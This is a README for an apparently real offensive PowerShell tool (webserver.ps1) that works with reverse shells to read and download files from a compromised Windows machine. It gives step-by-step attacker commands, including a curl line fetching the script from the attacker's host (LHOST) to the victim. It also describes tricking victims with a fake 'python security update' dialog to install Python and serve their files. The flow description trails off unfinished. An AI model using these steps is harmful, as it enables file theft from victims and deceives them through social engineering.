### :octocat: SYNOPSIS:

**cmdlet to read/browse/download files from compromised target machine (windows).**

   Author: r00t-3xp10it (SSA RedTeam @2020)<br />
   Tested Under: Windows 10 - Build 18363<br />
   Required Dependencies: python (http.server)<br />
   Optional Dependencies: curl|Start-BitsTransfer<br />
   PS cmdlet Dev version: v1.5<br />

<br />

### :octocat: The reason why:

   venom amsi evasion agents are reverse tcp shell's written in diferent languages (**ps|python|exe**).<br />
   Thats means attacker gets back a **cmd** prompt to interact with remote system. A fews days ago in a github<br />
   conversation **`@europol123`** have ask me how do i download files from compromissed machine using shell access ?<br /><br />
   **My response:** Use python http.server executed on target machine to build an webserver, and then access it on<br />
   attacker web browser to be abble to read/download/browse directorys. **<= REMARK:** http.server its limited to<br />
   what he can do derivated to remote directorys ACL permissions (F)(R)(W) attributes, depending of **shell** privileges ..<br /><br />
   **His response:** And if target machine does not have python (http.server) installed ??<br /><br />
   **My response:** Use Social Engineering technic to trick target user into installing python..<br />
   And thats the main reason why **[`webserver.ps1`](https://github.com/r00t-3xp10it/venom/blob/master/aux/webserver.ps1)** have born ...<br />
   **Note:** webserver.ps1 does not require admin privileges to work (but its limited without it) ..

<br />

### :octocat: Description

   This cmdlet has written to assist venom amsi evasion reverse tcp shell's (agents)<br />
   with the ability to download files from target machine. It uses social engineering<br />
   to trick target user into installing Python-3.9.0.exe as a python security update<br />
   if the target user does not have python installed. This cmdlet then uses curl native<br />
   binary (LolBin) to download/execute the python windows installer from www.python.org<br />
   The follow 4 steps describes how to use webserver.ps1 on venom reverse tcp shell's<br /><br />

   1º - Place this cmdlet in attacker machine apache2 webroot<br />
        **execute:** `cp venom/aux/webserver.ps1 /var/www/html/webserver.ps1`<br />
        **execute:** `service apache2 start` <= venom auto-starts apache2 for you.<br /><br />

   2º - Then upload the webserver using the reverse tcp shell prompt (handler)<br />
        **execute:** `cmd /c curl http://LHOST/webserver.ps1 -o %tmp%\webserver.ps1`<br /><br />

   3º - Now remote execute webserver using the reverse tcp shell prompt (handler)<br />
        **execute:** `powershell -W 1 -File "$Env:TMP\webserver.ps1" -SForce 3 -STime 16`<br /><br />

   4º - In attacker PC access **`'http://RHOST:8086/'`** (web browser) to read/browse/download files.<br />

<br />

### :octocat: Social Engineering

   If executed (webserver.ps1) without any **parameters** ...<br />
   - Then the cmdlet search for **python** installation<br />
     - **Found:** => Silent start the python http.server for us.<br />
        -- The next tasks will not be executed then --
   - The cmdlet search for **curl** installation (downloader)<br />
     - **Found:** => Download python-3.9.0.exe binary from python.og<br />
       - Remote Spawn's the Social Engineering MsgBox alerting for one python update<br />
         - search for python-3.9.0 in $Env:TMP remote folder<br />
           - **Found:** => Execute python windows installer<br />
           - **Not Found:** => Activate **`-SForce 4`** parameter to use powershell Start-BitsTransfer (downloader)<br />
             -- If **`-SForce`** parameter its **not** activated, then webserver.ps1 starts the http.server --<br /><br />

   If executed (webserver.ps1) with **`-SForce 2`** parameter ...<br />
   - Then the cmdlet search for **python** installation<br />
     - **Found:** => Silent start the python http.server for us.<br />
        -- The next tasks will not be executed then --<br />

     - **Not Found:** => Search for python-3.9.0 in $Env:TMP remote folder<br />
       - **found:** => Remote Spawn's the Social Engineering MsgBox alerting for one python update<br />
         - Executes python windows installer<br />
           - **`GOTO LOOP FUNCTION`**
       - **not found:** => download it using Start-BitsTransfer<br />
           - **`GOTO LOOP FUNCTION`**
         - search for **python** installation<br />
           - Search for python-3.9.0 in $Env:TMP remote folder<br />
             - Executes python windows installer<br />
               - **`GOTO LOOP FUNCTION`**
                 - search for **python** installation<br />

                   - Search for python-3.9.0 in $Env:TMP remote folder<br />
                     - 




<br /><br />

### :octocat: List of cmdlet parameters available

|parameter|description|type|default value|
|---|---|---|---|
|-SPath|webserver working directory (remote)|string|"$Env:UserProfile"|
|-SPort|webserver http port to use|int|"8086"|
|-SBin|webserver ip address to bind|string|$null **(*)**|
|-SForce|python installation social engineering|int|'0'|
|-STime|python installation delay time between loops|int|'16'|

**(*)** If not set any ip addr to bind, then webserver.ps1 auto-binds the remote ip addr.

